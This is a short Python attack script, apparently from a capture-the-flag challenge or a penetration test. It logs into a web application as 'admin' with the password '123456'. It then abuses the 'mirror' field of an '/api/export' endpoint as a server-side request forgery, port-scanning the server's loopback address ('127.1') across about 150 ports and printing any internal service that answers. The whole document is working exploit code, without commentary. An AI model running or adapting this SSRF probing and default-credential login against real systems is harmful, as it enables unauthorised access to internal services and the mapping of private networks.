from h import S, txt
import json, re
s=S(); s.post("/login",{"username":"admin","password":"123456"})
def probe(host,port,path="/"):
    st,hd,bd=s.req("POST","/api/export",json.dumps({"mirror":f"http://{host}:{port}{path}"}),{"Content-Type":"application/json"})
    d=txt(bd)
    try: m=json.loads(d).get("mirror_result",{})
    except Exception: return "PARSE", d[:100]
    e=m.get("error",""); b=m.get("body","")
    return ("OPEN", m.get("status"), (b or e)[:60]) if "refused" not in e else ("closed",)
hits=[]
for port in list(range(8000,8121))+[5000,5005,5555,6000,7000,7100,7200,7300,7400,7500,7600,7700,7800,7900,8086,8087,8088,8089,8090,8181,8443,8888,9000,9090,9200,9999,10000,10250,18080,28080]:
    r=probe("127.1",port)
    if r[0]!="closed":
        print(port, r); hits.append(port)
print("HITS", hits)
